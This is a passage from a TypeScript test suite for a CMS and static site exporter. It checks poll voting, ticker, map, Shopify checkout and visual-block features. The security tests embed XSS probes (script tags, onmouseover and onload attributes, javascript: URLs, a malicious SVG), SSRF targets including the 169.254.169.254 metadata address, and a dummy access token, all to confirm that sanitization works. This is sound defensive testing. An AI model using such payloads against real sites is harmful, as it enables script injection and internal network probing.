  const { startVerselioServer } = await import('./verselioServer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-poll-ip-'));
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const base = srv.url;
    const pollId = 'poll-editorial-test';
    const options = [
      { id: 'opt-a', label: 'Timber & Passive Solar' },
      { id: 'opt-b', label: 'Post-Quantum Static Publishing' },
    ];

    // Initial check for IP 1: hasVoted must be false
    const st1 = await fetch(`${base}/api/polls/${pollId}`, {
      headers: { 'x-forwarded-for': '203.0.113.10' },
    });
    assert.equal(st1.status, 200);
    const st1Json = (await st1.json()) as Record<string, unknown>;
    assert.equal(st1Json.hasVoted, false);
    assert.equal('voterIpHashes' in st1Json, false, 'Public status must never expose IP hashes');

    // First vote from IP 1 succeeds
    const v1 = await fetch(`${base}/api/polls/${pollId}/vote`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-forwarded-for': '203.0.113.10' },
      body: JSON.stringify({ optionId: 'opt-b', question: 'Next monograph?', options }),
    });
    assert.equal(v1.status, 200);
    const v1Json = (await v1.json()) as { accepted: boolean; counts: Record<string, number>; totalVotes: number };
    assert.equal(v1Json.accepted, true);
    assert.equal(v1Json.counts['opt-b'], 1);
    assert.equal(v1Json.totalVotes, 1);

    // Duplicate vote from same IP 1 is blocked with 409 Conflict
    const v1Dup = await fetch(`${base}/api/polls/${pollId}/vote`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-forwarded-for': '203.0.113.10' },
      body: JSON.stringify({ optionId: 'opt-a', question: 'Next monograph?', options }),
    });
    assert.equal(v1Dup.status, 409);
    const v1DupJson = (await v1Dup.json()) as { alreadyVoted: boolean; counts: Record<string, number>; totalVotes: number };
    assert.equal(v1DupJson.alreadyVoted, true);
    assert.equal(v1DupJson.totalVotes, 1, 'Duplicate IP vote must not increment tallies');

    // Distinct IP 2 can vote freely
    const v2 = await fetch(`${base}/api/polls/${pollId}/vote`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-forwarded-for': '198.51.100.42' },
      body: JSON.stringify({ optionId: 'opt-a', question: 'Next monograph?', options }),
    });
    assert.equal(v2.status, 200);
    const v2Json = (await v2.json()) as { accepted: boolean; counts: Record<string, number>; totalVotes: number };
    assert.equal(v2Json.accepted, true);
    assert.equal(v2Json.counts['opt-a'], 1);
    assert.equal(v2Json.counts['opt-b'], 1);
    assert.equal(v2Json.totalVotes, 2);

    // Confirm IP 1 sees hasVoted: true on subsequent GET
    const st1After = await fetch(`${base}/api/polls/${pollId}`, {
      headers: { 'x-forwarded-for': '203.0.113.10' },
    });
    const st1AfterJson = (await st1After.json()) as { hasVoted: boolean; totalVotes: number };
    assert.equal(st1AfterJson.hasVoted, true);
    assert.equal(st1AfterJson.totalVotes, 2);
  } finally {
    if (srv) await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Asset Ticker historical chart includes pointLabels, XSS-safe SVG attributes, and exported floating hover tooltip runtime', async () => {
  const { getAssetHistorySeries, renderAssetHistoryChartSvg, normalizeAssetTickerConfig } = await import(
    '../src/utils/assetTicker'
  );
  const btc = normalizeAssetTickerConfig({}).assets[0];
  const series = getAssetHistorySeries(btc, '7D');
  assert.equal(series.values.length, series.pointLabels.length);
  assert.ok(series.pointLabels.length >= 12);

  const svg = renderAssetHistoryChartSvg(
    { ...btc, symbol: '<script>x</script>' },
    '7D',
    '" onmouseover="alert(1)',
    true
  );
  assert.ok(!svg.includes('onmouseover="alert(1)"'), 'Unsafe accent color must be sanitized');
  assert.ok(!svg.includes('<script>'), 'Symbol must be XML/HTML escaped');
  assert.ok(svg.includes('<svg') && svg.includes('<path d="M ') && svg.includes(' C '));

  const html = renderBlocksToStaticHtml([
    {
      id: 'blk-at-tip',
      type: 'asset_ticker',
      data: {
        assetTicker: normalizeAssetTickerConfig({
          design: 'bloomberg-terminal',
          assets: [btc],
          showHistoricalChart: true,
          defaultPeriod: '1M',
        }),
      },
    },
  ]);
  assert.ok(html.includes('vsl-at-chart-tip'), 'Exported Asset Ticker must include CoinGecko-style floating tooltip box');
  assert.ok(html.includes('pointLabels'), 'Exported Asset Ticker payload must include pointLabels for hover readout');
});

test('Stock Ticker 20 themes, CTA Rainbow/Ripple, Pixel Image tiles, and export tree-shaking emit 0 bytes when unused', async () => {
  const { STOCK_TICKER_THEMES, normalizeStockTickerConfig } = await import('../src/utils/stockTicker');
  const { computePixelImageTiles, normalizeCtaButton, normalizePixelImageConfig } = await import(
    '../src/utils/advancedBlocks'
  );
  const { analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');

  assert.equal(STOCK_TICKER_THEMES.length, 20, 'Stock Ticker must provide 20 customizable themes');
  const stCfg = normalizeStockTickerConfig({ theme: 'bloomberg-amber', speedSec: 20 });
  assert.equal(stCfg.theme, 'bloomberg-amber');
  assert.ok(stCfg.assets.length >= 4);

  const cta = normalizeCtaButton({
    label: 'Launch Studio',
    url: 'https://verselio.example',
    rainbowEffect: true,
    rippleEffect: true,
    rippleColor: '#00ffaa',
  });
  assert.equal(cta.rainbowEffect, true);
  assert.equal(cta.rippleEffect, true);
  assert.equal(cta.rippleColor, '#00ffaa');

  const pixCfg = normalizePixelImageConfig({ enabled: true, gridPreset: '6x4', maxDelayMs: 800 });
  const tiles = computePixelImageTiles(pixCfg, 'test-seed');
  assert.equal(tiles.length, 24);
  assert.ok(tiles.every((t) => t.clipPath.startsWith('polygon(') && t.delayMs >= 0 && t.delayMs <= 800));

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-tree-v4-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const baseState = cms.getState();

    // Baseline export without Stock Ticker, Pixel Image, or CTA Ripple -> 0 bytes emitted for those modules
    const baseManifest = analyzeExportFeatures(baseState);
    assert.equal(baseManifest.hasStockTicker, false);
    assert.equal(baseManifest.hasPixelImage, false);
    assert.equal(baseManifest.hasCtaRipple, false);
    const baseZip = await JSZip.loadAsync((await buildStaticSiteZip(baseState)).zipBuffer);
    const baseCss = (await baseZip.file('assets/style.css')?.async('string')) || '';
    const baseJs = (await baseZip.file('assets/site-fx.js')?.async('string')) || '';
    assert.ok(!baseCss.includes('.vsl-st-track'), 'Stock Ticker CSS must be tree-shaken out when unused');
    assert.ok(!baseCss.includes('.vsl-pixel-img'), 'Pixel Image CSS must be tree-shaken out when unused');
    assert.ok(!baseJs.includes('data-vsl-ripple'), 'CTA Ripple JS must be tree-shaken out when unused');

    // Enriched export with Stock Ticker, Rainbow+Ripple CTA, and Pixel Image -> all included cleanly
    const richState = cms.updateState((s) => {
      s.pages.push({
        ...s.pages[0],
        id: 'pg-modern-v4',
        title: 'Modern Blocks V4',
        slug: 'modern-blocks-v4',
        status: 'published',
        updatedAt: new Date().toISOString(),
        excerpt: 'Showcase of Stock Ticker, Rainbow Ripple CTA, and Pixel Image',
        blocks: [
          {
            id: 'blk-st-1',
            type: 'stock_ticker',
            data: {
              stockTicker: normalizeStockTickerConfig({ theme: 'wall-street-led', speedSec: 22 }),
            },
          },
          {
            id: 'blk-cta-1',
            type: 'cta_button',
            data: {
              ctaButton: normalizeCtaButton({
                label: 'Explore Rainbow Ripple',
                url: 'https://verselio.example',
                rainbowEffect: true,
                rippleEffect: true,
                rippleColor: '#38bdf8',
              }),
            },
          },
          {
            id: 'blk-img-1',
            type: 'image',
            data: {
              url: '/src/assets/images/hero_architecture_studio_1796979379396.jpg',
              alt: 'Architecture Studio',
              pixelAnimation: {
                enabled: true,
                gridPreset: '6x4',
                grayscaleAnimation: true,
                maxDelayMs: 600,
                colorRevealMs: 1100,
                triggerOnScroll: true,
              },
            },
          },
        ],
      });
    });

    const richManifest = analyzeExportFeatures(richState);
    assert.equal(richManifest.hasStockTicker, true);
    assert.equal(richManifest.hasPixelImage, true);
    assert.equal(richManifest.hasCtaRipple, true);
    const richZip = await JSZip.loadAsync((await buildStaticSiteZip(richState)).zipBuffer);
    const pageHtml = (await richZip.file('modern-blocks-v4.html')?.async('string')) || '';
    const richCss = (await richZip.file('assets/style.css')?.async('string')) || '';
    const richJs = (await richZip.file('assets/site-fx.js')?.async('string')) || '';
    assert.ok(pageHtml.includes('data-vsl-stock-ticker="true"') && pageHtml.includes('vsl-st-theme-wall-street-led'));
    assert.ok(pageHtml.includes('is-rainbow') && pageHtml.includes('data-vsl-ripple="true"'));
    assert.ok(pageHtml.includes('data-vsl-pixel-img="true"') && pageHtml.includes('vsl-pixel-tile'));
    assert.ok(richCss.includes('.vsl-st-track') && richCss.includes('.vsl-pixel-img-wrap') && richCss.includes('.vsl-cta-btn.is-rainbow'));
    assert.ok(richJs.includes('data-vsl-ripple') && richJs.includes('data-vsl-pixel-img'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Detailed per-country World Map uses 1:50m Natural Earth vector detail, capital/major cities, neighbor labels, and metric scale bar', async () => {
  const { getCompiledScopedAtlas } = await import('../src/utils/worldMapAtlas');
  const { renderWorldMapChartSvg } = await import('../src/utils/advancedCharts');

  const worldAtlas = getCompiledScopedAtlas({ scope: 'world', projectionId: 'natural-earth' });
  const frAtlas = getCompiledScopedAtlas({ scope: 'country', countryCode: 'FR', projectionId: 'natural-earth' });

  assert.equal(worldAtlas.atlasScale, '110m', 'Full-world overview keeps fast 1:110m geometry');
  assert.equal(frAtlas.atlasScale, '50m', 'Country focus uses high-detail 1:50m geometry');

  const fr110 = worldAtlas.byCode.get('FR');
  const fr50 = frAtlas.byCode.get('FR');
  assert.ok(fr110 && fr50);
  assert.ok(
    fr50.path.length > fr110.path.length * 1.4,
    `Expected 1:50m FR coastline (${fr50.path.length} chars) to have significantly higher detail than 1:110m (${fr110.path.length} chars)`
  );
  assert.ok(frAtlas.cities.some((c) => c.name === 'Paris' && c.isCapital), 'France map must include Paris capital marker');
  assert.ok(frAtlas.cities.length >= 4, 'France map should project major cities');
  assert.ok(frAtlas.neighborLabels.length >= 2, 'France map should include muted neighbor labels');
  assert.ok(frAtlas.scaleBar && frAtlas.scaleBar.km >= 50 && frAtlas.scaleBar.widthPx >= 44, 'Country map must include metric scale bar');

  const svg = renderWorldMapChartSvg({
    chartType: 'worldmap',
    title: 'France Regional Distribution',
    labels: [],
    datasets: [],
    legendPosition: 'bottom',
    showGrid: true,
    smoothTension: 0.3,
    heightPx: 420,
    worldMapScope: 'country',
    worldMapCountry: 'FR',
    worldMapMode: 'both',
    worldMapStyle: 'classic-atlas',
    worldMapData: [{ id: 'fr-1', code: 'FR', name: 'France', value: 86 }],
  });
  assert.ok(svg.includes('data-atlas-scale="50m"'));
  assert.ok(svg.includes('vsl-worldmap-cities') && svg.includes('Paris'));
  assert.ok(svg.includes('vsl-worldmap-scalebar') && svg.includes('km'));
  assert.ok(svg.includes('vsl-worldmap-neighbors'));
});

test('Shopify Checkout builds verified HTTPS cart permalinks, blocks malicious domains, and never leaks tokens in static exports', async () => {
  const { buildShopifyCheckoutUrl } = await import('../src/utils/store');
  const { sanitizeShopifyDomain } = await import('../src/utils/security');
  const { startVerselioServer } = await import('./verselioServer');

  assert.equal(sanitizeShopifyDomain('https://verselio-atelier.myshopify.com/'), 'verselio-atelier.myshopify.com');
  assert.equal(sanitizeShopifyDomain('javascript:alert(1)'), '');
  assert.equal(sanitizeShopifyDomain('127.0.0.1'), '');
  assert.equal(sanitizeShopifyDomain('169.254.169.254'), '');

  const url = buildShopifyCheckoutUrl({
    storeDomain: 'verselio-atelier.myshopify.com',
    items: [{ productId: 'p1', quantity: 2 }],
    products: [
      {
        id: 'p1',
        title: 'Monograph',
        slug: 'monograph',
        price: 50,
        currency: 'USD',
        image: '',
        description: '',
        sizes: [],
        options: [],
        stock: 10,
        active: true,
        shopifyVariantId: '44901234567890',
      },
    ],
    couponCode: 'VERSELIO15',
    customerEmail: 'buyer@example.com',
    orderId: 'VSL-123',
  });
  assert.ok(url?.startsWith('https://verselio-atelier.myshopify.com/cart/44901234567890:2?'));
  assert.ok(url?.includes('discount=VERSELIO15'));

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-shopify-'));
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    const preStore = new FlatFileCmsStore(tmpDir);
    const storeState = preStore.updateState((s) => {
      s.paymentGateways.shopify = {
        enabled: true,
        storeDomain: 'verselio-atelier.myshopify.com',
        checkoutMode: 'cart-permalink',
        defaultVariantId: '44901234567890',
        notePrefix: 'Verselio Store',
        label: 'Shopify Checkout',
      };
      s.products[0].shopifyVariantId = '44901234567890';
    });
    preStore.savePaymentSecrets({ shopifyStorefrontToken: 'shpat_secret_never_export_1234567890' });

    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });

    const { zipBuffer } = await buildStaticSiteZip(storeState);
    const zip = await JSZip.loadAsync(zipBuffer);
    const storeJson = (await zip.file('store-data.json')?.async('string')) || '';
    assert.ok(storeJson.includes('verselio-atelier.myshopify.com'));
    assert.ok(!storeJson.includes('shpat_secret'), 'Shopify token must NEVER leak into store-data.json');

    const res = await fetch(`${srv.url}/api/store/checkout`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        items: [{ productId: storeState.products[0].id, quantity: 1 }],
        customerName: 'Claire Laurent',
        customerEmail: 'claire@example.com',
        shippingAddress: '42 Rue de Rivoli, Paris',
        gatewayId: 'shopify',
        source: 'public-store',
      }),
    });
    assert.equal(res.status, 201);
    const json = (await res.json()) as { ok: boolean; order: { id: string; paymentReference: string; shopifyCheckoutUrl?: string } };
    assert.equal(json.ok, true);
    assert.ok(json.order.shopifyCheckoutUrl?.startsWith('https://verselio-atelier.myshopify.com/cart/44901234567890:1?'));
    // Verify 64-bit (16 hex chars) payment reference entropy + timing-safe invoice auth check
    assert.match(json.order.paymentReference, /^PAY-SHO-[A-F0-9]{16}$/);

    const badInv = await fetch(`${srv.url}/api/store/orders/${encodeURIComponent(json.order.id)}/invoice.pdf?ref=PAY-SHO-0000000000000000`);
    assert.equal(badInv.status, 403, 'Wrong payment reference must be rejected with 403');
    const okInv = await fetch(`${srv.url}/api/store/orders/${encodeURIComponent(json.order.id)}/invoice.pdf?ref=${encodeURIComponent(json.order.paymentReference)}`);
    assert.equal(okInv.status, 200);
  } finally {
    if (srv) await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Security PoC: SSRF private/metadata URLs blocked, unsafe HTML upload rejected, SVG script stripped, and media headers hardened', async () => {
  const { isSafeHttpEmbedUrl } = await import('../src/utils/advancedBlocks');
  const { isPrivateOrReservedHost, sanitizeSvgMarkup } = await import('../src/utils/security');
  const { startVerselioServer } = await import('./verselioServer');

  // 1. SSRF / private IP & metadata endpoint blocking
  assert.equal(isPrivateOrReservedHost('169.254.169.254'), true);
  assert.equal(isPrivateOrReservedHost('127.0.0.1'), true);
  assert.equal(isPrivateOrReservedHost('10.0.0.5'), true);
  assert.equal(isPrivateOrReservedHost('172.16.4.2'), true);
  assert.equal(isPrivateOrReservedHost('192.168.1.1'), true);
  assert.equal(isPrivateOrReservedHost('localhost'), true);
  assert.equal(isPrivateOrReservedHost('[::1]'), true);
  assert.equal(isPrivateOrReservedHost('[fe80::1]'), true);
  assert.equal(isPrivateOrReservedHost('youtube.com'), false);
  assert.equal(isSafeHttpEmbedUrl('http://169.254.169.254/latest/meta-data/'), false);
  assert.equal(isSafeHttpEmbedUrl('http://127.0.0.1:3000/api/cms/state'), false);
  assert.equal(isSafeHttpEmbedUrl('https://www.youtube.com/watch?v=dQw4w9WgXcQ'), true);

  // 2. SVG sanitization strips scripts and inline event handlers
  const dirtySvg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script><a href="javascript:alert(3)"><circle cx="10" cy="10" r="8"/></a></svg>';
  const cleanSvg = sanitizeSvgMarkup(dirtySvg);
  assert.ok(!/<script/i.test(cleanSvg));
  assert.ok(!/onload=/i.test(cleanSvg));
  assert.ok(!/javascript:/i.test(cleanSvg));
  assert.ok(cleanSvg.includes('<circle'));

  // 3. Server upload validation rejects .html, sanitizes .svg, and serves media with nosniff + sandbox CSP
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-sec-poc-'));
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    const preStore = new FlatFileCmsStore(tmpDir);
    assert.throws(
      () => preStore.saveUploadedMedia('evil.html', Buffer.from('<script>alert(1)</script>').toString('base64')),
      /Unsupported or unsafe file extension/
    );
    const savedSvg = preStore.saveUploadedMedia('badge.svg', Buffer.from(dirtySvg, 'utf8').toString('base64'));

    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const mediaRes = await fetch(`${srv.url}${savedSvg.url}`);
    assert.equal(mediaRes.status, 200);
    assert.equal(mediaRes.headers.get('x-content-type-options'), 'nosniff');
    assert.ok((mediaRes.headers.get('content-security-policy') || '').includes('sandbox'));
    const bodyText = await mediaRes.text();
    assert.ok(!/<script/i.test(bodyText) && !/onload=/i.test(bodyText), 'Served SVG must have scripts and event handlers removed');
  } finally {
    if (srv) await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Background Block provides all 21 variants (14 classic + 7 animated gradient), 20 themed presets, SSRF-safe video URL validation, and XSS-safe HTML5 rendering', async () => {
  const {
    BACKGROUND_THEME_PRESETS,
    BACKGROUND_VARIANT_LIST,
    normalizeBackgroundBlock,
    sanitizeVideoUrl,
  } = await import('../src/utils/visualBlocks');

  assert.equal(BACKGROUND_VARIANT_LIST.length, 21, 'Background block must support all 21 variants (14 classic + 7 animated gradient)');
  assert.equal(BACKGROUND_THEME_PRESETS.length, 20, 'Background block must provide 20 ready-made themed presets');

  assert.equal(sanitizeVideoUrl('javascript:alert(1)'), '');
  assert.equal(sanitizeVideoUrl('http://127.0.0.1/secret.mp4'), '');
  assert.equal(sanitizeVideoUrl('http://169.254.169.254/meta.mp4'), '');
  assert.equal(sanitizeVideoUrl('https://cdn.example.com/reel.mp4'), 'https://cdn.example.com/reel.mp4');
  assert.equal(sanitizeVideoUrl('/api/media/local-clip.mp4'), '/api/media/local-clip.mp4');

  const html = renderBlocksToStaticHtml([
    {
      id: 'bg-vid',
      type: 'background',
      data: {
        backgroundBlock: normalizeBackgroundBlock({
          variant: 'video',
          videoUrl: 'https://cdn.example.com/ambient.mp4',
          heading: '<script>evil()</script>Studio Film',
        }),
      },
    },
    {
      id: 'bg-dot',
      type: 'background',
      data: {
        backgroundBlock: normalizeBackgroundBlock({
          variant: 'dot-distortion-shader',
          animated: true,
          interactive: true,
        }),
      },
    },
    {
      id: 'bg-rip',
      type: 'background',
      data: {
        backgroundBlock: normalizeBackgroundBlock({
          variant: 'ripple-boxes',
        }),
      },
    },
    {
      id: 'bg-noise',
      type: 'background',
      data: {
        backgroundBlock: normalizeBackgroundBlock({
          variant: 'noise-grid',
        }),
      },
    },
  ]);

  assert.ok(html.includes('<video class="vsl-bg-video" src="https://cdn.example.com/ambient.mp4"'));
  assert.ok(!html.includes('<script>evil()</script>'), 'Heading text must be HTML-escaped');
  assert.ok(html.includes('data-vsl-bg-canvas="true"') && html.includes('vsl-bg-shader-cfg'));
  assert.ok(html.includes('data-vsl-bg-ripple-grid="true"') && html.includes('data-rbox="71"'));
  assert.ok(html.includes('vsl-bg-noise-svg') && html.includes('feTurbulence'));
});

test('Hero Image Parallax exports per-entry intensity, direction, and scale for both Posts and Pages', async () => {
  const { normalizeHeroParallax } = await import('../src/utils/visualBlocks');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-hero-par-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const baseState = store.getState();
    const imgUrl = baseState.media.find((m) => m.kind === 'image')?.url || baseState.posts[0].heroImage;
    const parallaxCfg = normalizeHeroParallax({
      enabled: true,
      intensity: 34,
      direction: 'down',
      scale: 1.18,
    });

    const testState = {
      ...baseState,
      posts: baseState.posts.map((p, idx) =>
        idx === 0 ? { ...p, heroImage: imgUrl, heroParallax: parallaxCfg } : p
      ),
      pages: baseState.pages.map((pg, idx) =>
        idx === 0
          ? { ...pg, status: 'published' as const, slug: 'parallax-about', heroImage: imgUrl, heroParallax: parallaxCfg }
          : pg
      ),
    };

    const { zipBuffer } = await buildStaticSiteZip(testState);
    const zip = await JSZip.loadAsync(zipBuffer);
    const postSlug = testState.posts[0].slug;
    const postHtml = (await zip.file(`posts/${postSlug}.html`)?.async('string')) || '';
    const pageHtml = (await zip.file('parallax-about.html')?.async('string')) || '';
    const runtimeJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';

    for (const doc of [postHtml, pageHtml]) {
      assert.ok(doc.includes('vsl-hero-parallax-stage'), 'Exported entry must wrap parallax hero image');
      assert.ok(doc.includes('data-vsl-parallax="true"'));
      assert.ok(doc.includes('data-parallax-intensity="34"'));
      assert.ok(doc.includes('data-parallax-dir="down"'));
      assert.ok(doc.includes('data-parallax-scale="1.18"'));
    }
    assert.ok(runtimeJs.includes('data-parallax-intensity'), 'Static runtime must read per-entry parallax attributes');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Lamp Effect, Chromatic Image, and 3D Pin blocks render semantic HTML5 markup with strict URL and color sanitization', async () => {
  const { normalizeChromaticImage, normalizeLampEffect, normalizePin3d } = await import(
    '../src/utils/visualBlocks'
  );

  const html = renderBlocksToStaticHtml([
    {
      id: 'blk-lamp',
      type: 'lamp_effect',
      data: {
        lampEffect: normalizeLampEffect({
          heading: 'Radiant Editorial Stage',
          badgeText: 'FEATURED',
          ctaLabel: 'Explore',
          ctaUrl: 'javascript:alert(1)',
          lampColor: '#06b6d4',
        }),
      },
    },
    {
      id: 'blk-chr',
      type: 'image',
      data: {
        url: 'https://example.com/photo.jpg',
        alt: 'Studio architecture',
        chromaticEffect: normalizeChromaticImage({
          enabled: true,
          intensity: 12,
          trigger: 'hover',
          tilt3d: true,
          displacementWave: true,
        }),
      },
    },
    {
      id: 'blk-pin',
      type: 'pin_3d',
      data: {
        pin3d: normalizePin3d({
          pinLabel: 'verselio.studio',
          href: 'https://verselio.studio/docs',
          title: '3D Spatial Beacon',
          theme: 'midnight',
          tiltAngleDeg: 42,
        }),
      },
    },
  ]);

  assert.ok(html.includes('data-vsl-lamp="true"') && html.includes('vsl-lamp-cone is-left'));
  assert.ok(!html.includes('javascript:alert(1)'), 'Unsafe CTA URL must be stripped');
  assert.ok(
    html.includes('data-vsl-chromatic="true"') &&
      html.includes('vsl-chr-layer is-r') &&
      html.includes('vsl-chr-layer is-b') &&
      html.includes('has-chromatic-wave')
  );
  assert.ok(
    html.includes('data-vsl-pin3d="true"') &&
      html.includes('vsl-pin3d-theme-midnight') &&
      html.includes('vsl-pin3d-ring is-r3')
  );
});

test('Disintegrating Gallery and new visual blocks are strictly tree-shaken (0 bytes when unused, full CSS/JS when used)', async () => {
  const { analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');
  const {
    normalizeBackgroundBlock,
    normalizeChromaticImage,
    normalizeDisintegratingGallery,
    normalizeLampEffect,
    normalizePin3d,
  } = await import('../src/utils/visualBlocks');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-vis-ts-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const baseState = store.getState();

    const cleanManifest = analyzeExportFeatures(baseState);
    assert.equal(cleanManifest.hasBackgroundBlock, false);
    assert.equal(cleanManifest.hasLampEffect, false);
    assert.equal(cleanManifest.hasChromaticImage, false);
    assert.equal(cleanManifest.hasPin3d, false);
    assert.equal(cleanManifest.hasDisintegratingGallery, false);

    const { zipBuffer: cleanZipBuf } = await buildStaticSiteZip(baseState);
    const cleanZip = await JSZip.loadAsync(cleanZipBuf);
    const cleanCss = (await cleanZip.file('assets/style.css')?.async('string')) || '';
    const cleanJs = (await cleanZip.file('assets/site-fx.js')?.async('string')) || '';
    assert.ok(!cleanCss.includes('.vsl-lamp-block'));
    assert.ok(!cleanCss.includes('.vsl-pin3d-container'));
    assert.ok(!cleanCss.includes('.vsl-dg-block'));
    assert.ok(!cleanJs.includes('data-vsl-disintegrating-gallery'));

    const imgUrl = baseState.media.find((m) => m.kind === 'image')?.url || '/api/media/sample.jpg';
    const richPage = {
      ...baseState.pages[0],
      id: 'pg-visual-suite',
      slug: 'visual-suite',
      title: 'Visual Suite Showcase',
      status: 'published' as const,
      editorMode: 'blocks' as const,
      blocks: [
        { id: 'b1', type: 'background' as const, data: { backgroundBlock: normalizeBackgroundBlock({ variant: 'ripple-boxes' }) } },
        { id: 'b2', type: 'lamp_effect' as const, data: { lampEffect: normalizeLampEffect() } },
        { id: 'b3', type: 'image' as const, data: { url: imgUrl, alt: 'Chromatic', chromaticEffect: normalizeChromaticImage({ enabled: true }) } },
        { id: 'b4', type: 'pin_3d' as const, data: { pin3d: normalizePin3d({ imageUrl: imgUrl }) } },
        {
          id: 'b5',
          type: 'disintegrating_gallery' as const,
          data: {
            disintegratingGallery: normalizeDisintegratingGallery({
              items: [
                { id: 'i1', url: imgUrl, alt: 'Frame One', title: 'Frame One' },
                { id: 'i2', url: imgUrl, alt: 'Frame Two', title: 'Frame Two' },
              ],
            }),
          },
        },
      ],
    };

    const richState = { ...baseState, pages: [...baseState.pages, richPage] };
    const richManifest = analyzeExportFeatures(richState);
    assert.equal(richManifest.hasBackgroundBlock, true);
    assert.equal(richManifest.hasLampEffect, true);
    assert.equal(richManifest.hasChromaticImage, true);
    assert.equal(richManifest.hasPin3d, true);
    assert.equal(richManifest.hasDisintegratingGallery, true);

    const { zipBuffer: richZipBuf } = await buildStaticSiteZip(richState);
    const richZip = await JSZip.loadAsync(richZipBuf);
    const richHtml = (await richZip.file('visual-suite.html')?.async('string')) || '';
    const richCss = (await richZip.file('assets/style.css')?.async('string')) || '';
    const richJs = (await richZip.file('assets/site-fx.js')?.async('string')) || '';

    assert.ok(richHtml.includes('data-vsl-disintegrating-gallery="true"') && richHtml.includes('data-vsl-dg-canvas="true"'));
    assert.ok(richCss.includes('.vsl-bg-ripple-grid') && richCss.includes('.vsl-lamp-block') && richCss.includes('.vsl-pin3d-card') && richCss.includes('.vsl-chromatic-wrap') && richCss.includes('.vsl-dg-canvas'));
    assert.ok(richJs.includes('data-vsl-bg-ripple-grid') && richJs.includes('data-vsl-lamp') && richJs.includes('data-vsl-chromatic') && richJs.includes('data-vsl-disintegrating-gallery'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Upgraded Animator Studio exports Transparency, SVG Path, Draw Path keyframes, Raster Effects, Media Image layers, and Align coordinates', async () => {
  const { renderAnimationToStaticSvg } = await import('../src/utils/content');
  const {
    ANIMATOR_PATH_PRESETS,
    buildAnimRasterCssFilter,
    computeAlignedCoords,
    normalizeAnimDrawPath,
    normalizeAnimRasterEffects,
    sanitizeSvgPathData,
  } = await import('../src/utils/visualBlocks');

  const centered = computeAlignedCoords('center-both', { width: 100, height: 60 }, 500, 300, { x: 10, y: 10 });
  assert.deepEqual(centered, { x: 200, y: 120 });
  const rightBottom = computeAlignedCoords('right', { width: 80, height: 40 }, 500, 300, { x: 10, y: 20 }, 20);
  assert.equal(rightBottom.x, 400);

  const safePath = sanitizeSvgPathData('M 0 0 L 100 50" onload="alert(1)');
  assert.ok(!safePath.includes('"') && !safePath.includes('onload') && !safePath.includes('(') && safePath.startsWith('M 0 0 L 100 50'));

  const filterCss = buildAnimRasterCssFilter(
    normalizeAnimRasterEffects({ blurPx: 3, glowPx: 12, glowColor: '#38bdf8', contrast: 130 })
  );
  assert.ok(filterCss.includes('blur(3px)') && filterCss.includes('contrast(130%)') && filterCss.includes('drop-shadow(0 0 12px #38bdf8)'));

  const svg = renderAnimationToStaticSvg({
    id: 'anim-pro',
    name: 'Pro Studio Timeline',
    width: 600,
    height: 300,
    fps: 30,
    durationMs: 2400,
    background: '#090d16',
    triggers: [],
    updatedAt: new Date().toISOString(),
    layers: [
      {
        id: 'l-path',
        name: 'Signature Path',
        shape: 'path',
        fill: 'none',
        stroke: '#38bdf8',
        width: 190,
        height: 80,
        pathData: ANIMATOR_PATH_PRESETS[1].d,
        layerOpacity: 0.75,
        blendMode: 'screen',
        drawPath: normalizeAnimDrawPath({ enabled: true, mode: 'draw-loop', strokeWidth: 4, dashLength: 520 }),
        rasterEffects: normalizeAnimRasterEffects({ glowPx: 10, glowColor: '#38bdf8' }),
        keyframes: [
          { timeMs: 0, x: 40, y: 60, scale: 1, rotation: 0, opacity: 0.8 },
          { timeMs: 2400, x: 200, y: 60, scale: 1, rotation: 0, opacity: 1 },
        ],
      },
      {
        id: 'l-img',
        name: 'Photo Asset',
        shape: 'image',
        fill: '#ffffff',
        stroke: '#ffffff',
        width: 120,
        height: 80,
        imageUrl: 'https://example.com/asset.jpg',
        layerOpacity: 0.9,
        keyframes: [{ timeMs: 0, x: 12, y: 12, scale: 1, rotation: 0, opacity: 1 }],
      },
      {
        id: 'l-hidden',
        name: 'Hidden Layer',
        shape: 'rect',
        fill: '#ef4444',
        stroke: '#ef4444',
        width: 40,
        height: 40,
        hidden: true,
        keyframes: [{ timeMs: 0, x: 0, y: 0, scale: 1, rotation: 0, opacity: 1 }],
      },
    ],
  });

  assert.ok(svg.includes('<path') && svg.includes('d="M 10 64'), 'Exported SVG must render path layer');
